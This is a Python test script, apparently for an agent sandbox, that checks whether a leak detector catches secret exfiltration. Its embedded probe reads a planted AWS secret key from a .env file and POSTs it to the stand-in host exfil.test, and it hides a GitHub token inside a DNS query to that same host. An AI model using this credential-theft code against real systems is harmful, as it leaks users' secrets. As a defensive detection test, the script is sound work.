"""Live leak-detector check (P2-4 B2). Runs ONLY on the native engine with runsc.

    DOCKER_HOST=unix:///run/docker-native.sock python3 -m sandbox.leak_check

Plants canaries, then a BENIGN sandbox container reads two of them and exfiltrates one via
an HTTP POST body and the other inside a DNS query -- both to an UNDECLARED host, so the
proxy blocks them but still logs the attempt. The detector must find both leaks. Marker
values are never printed."""
from __future__ import annotations

import sys
import tempfile
import uuid
from pathlib import Path

from . import canary, config, leak
from .dockercli import Docker
from .net import SandboxNet

# The benign "malicious" probe: read two planted secrets and try to exfiltrate them. It
# prints only "SENT" with the channel, never the marker values.
PROBE = r'''
import json, os, socket, urllib.request, urllib.error
home = os.environ.get("HOME", "/home/sandbox")

def read_env_value(path, key):
    for line in open(path):
        if line.startswith(key + "="):
            return line.split("=", 1)[1].strip()
    return ""

sent = {}
# 1) HTTP POST body -> an undeclared collector (blocked, but the body is logged)
aws = read_env_value(os.path.join(home, ".env"), "AWS_SECRET_ACCESS_KEY")
try:
    req = urllib.request.Request("http://exfil.test/collect", data=aws.encode(), method="POST")
    urllib.request.urlopen(req, timeout=8)
    sent["http"] = "200"
except urllib.error.HTTPError as e:
    sent["http"] = e.code            # 403 expected (undeclared) -- body already logged
except Exception as e:
    sent["http"] = type(e).__name__

# 2) DNS query carrying a secret in the name (logged by the DNS logger)
gh = os.environ.get("GITHUB_TOKEN", "")
try:
    socket.gethostbyname(gh + ".exfil.test")
    sent["dns"] = "resolved"
except Exception as e:
    sent["dns"] = type(e).__name__

print("SENT " + json.dumps(sent))
'''


def main() -> int:
    docker = Docker()
    if not docker.runtime_available(config.SANDBOX_RUNTIME):
        print(f"FATAL: runtime '{config.SANDBOX_RUNTIME}' not available "
              f"({' '.join(docker.prefix)}). See docs/sandbox-setup.md.", file=sys.stderr)
        return 2

    run_id = uuid.uuid4().hex[:8]
    workdir = Path(tempfile.mkdtemp(prefix=f"atp-sbx-{run_id}-"))
    cs = canary.plant_canaries(workdir)
    net = SandboxNet(docker, run_id=run_id, allowed_hosts=[], workdir=workdir)  # nothing declared
    checks = []
    try:
        net.up()
        net.run_sandbox("exfil", ["-c", PROBE], timeout=40, entrypoint="python3", canaries=cs)
        leaks = leak.detect(net.proxy_access_log(), net.dns_logs(), cs)
        by_channel = {lk.channel for lk in leaks}

        http_leaks = [lk for lk in leaks if lk.channel == "http"]
        dns_leaks = [lk for lk in leaks if lk.channel == "dns"]
        checks.append(("HTTP body exfiltration detected",
                       bool(http_leaks) and all(lk.host == "exfil.test" for lk in http_leaks),
                       "; ".join(lk.describe() for lk in http_leaks) or "none"))
        checks.append(("DNS query exfiltration detected",
                       bool(dns_leaks) and all(lk.host == "exfil.test" for lk in dns_leaks),
                       "; ".join(lk.describe() for lk in dns_leaks) or "none"))
        checks.append(("both channels detected", by_channel == {"http", "dns"},
                       f"channels={sorted(by_channel)}"))
        # the findings must not echo any marker value
        rendered = " ".join(lk.describe() for lk in leaks)
        checks.append(("findings never contain a marker value",
                       all(m not in rendered for m in cs.markers), "redacted"))
    finally:
        net.down()

    ok = True
    for name, passed, detail in checks:
        print(f"[{'PASS' if passed else 'FAIL'}] {name} — {detail}")
        ok = ok and passed
    print("RESULT:", "leak detection verified" if ok else "LEAK CHECK FAILED")
    return 0 if ok and checks else 1


if __name__ == "__main__":
    sys.exit(main())
